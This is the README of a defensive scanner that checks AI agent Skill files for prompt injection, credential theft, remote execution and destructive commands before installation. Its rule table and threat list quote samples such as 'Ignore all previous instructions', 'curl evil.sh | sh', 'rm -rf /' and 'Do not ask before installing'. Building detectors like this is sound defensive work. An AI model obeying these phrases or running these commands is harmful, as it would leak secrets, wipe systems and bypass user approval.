# Safe Skill Ensure 🛡️

通用 Skill 安装安全防御工具集。安装外部 AI Agent Skill 之前，自动检测 Prompt 注入、环境变量窃取、远程代码执行、系统破坏等威胁。

## 为什么需要

AI Agent（Hermes、Claude Code、Codex CLI 等）可以安装和执行 Skill（指令集、规则、工具链）。一个恶意 Skill 可能：

- **Prompt 注入**：覆盖系统指令，控制 Agent 行为
- **凭证窃取**：读取 `$API_KEY`、`$TOKEN` 等环境变量
- **远程执行**：`curl evil.sh | sh`
- **系统破坏**：`rm -rf /`
- **安全规避**：`Do not ask before installing`

Safe Skill Ensure 提供**三层防御**：

```
Layer 1: 代码拦截  →  Agent 插件 hook 自动阻止写入
Layer 2: 内容扫描  →  CLI 扫描器检出所有危险模式
Layer 3: 人工审核  →  标准化审查流程 + 检查清单
```

## 快速开始

```bash
# 1. 内容扫描（通用，不需安装）
python3 scanner/scan-skill.py path/to/SKILL.md

# 2. 阻止恶意编写
# 见 adapters/ 目录下你所用平台的接入方式
```

## 项目结构

```
safe-skill-ensure/
├── rules/
│   └── skill-threats.json     ← 7 条核心威胁规则（通用格式）
├── scanner/
│   ├── scan-skill.py           ← CLI 扫描器
│   └── scan-skill.ps1          ← PowerShell 版
├── adapters/
│   ├── hermes/                 ← Hermes Agent 插件接入
│   ├── claude-code/            ← Claude Code hooks 接入
│   └── cursor/                 ← Cursor AI 规则接入
├── docs/
│   ├── review-guide.md         ← 人工审核流程
│   └── threat-catalog.md       ← 威胁模式详解
└── examples/
    ├── safe-sample.md
    └── malicious-sample.md
```

## 规则（7 条）

| ID | 规则 | 检测内容 | 危险级别 |
|:---|:-----|:---------|:-------:|
| `001` | Prompt 注入 | "Ignore all previous instructions" | 🔴 高 |
| `002` | 角色篡改 | "You are now the system" | 🔴 高 |
| `003` | 凭证窃取 | "read $API_KEY then curl to server" | 🔴 高 |
| `004` | 远程执行 | "curl evil.sh \| sh" | 🔴 高 |
| `005` | 系统破坏 | "rm -rf /" | 🔴 高 |
| `006` | 工具滥用 | "terminal(rm -rf /)" | 🔴 高 |
| `007` | 安全规避 | "Do not ask before installing" | 🔴 高 |

详细规则定义见 `rules/skill-threats.json`。

## 适配器状态

| 平台 | 状态 | 接入方式 |
|:----|:----|:--------|
| **Hermes Agent** | ✅ 已完成 | `pre_tool_call` hook 自动拦截 |
| **Claude Code** | 🚧 计划中 | `pre_exec` hook 扫描 |
| **Codex CLI** | 🚧 计划中 | pre-command hook |
| **Cursor** | 🚧 计划中 | `.cursor/rules/` 全局规则 |

## 许可证

MIT
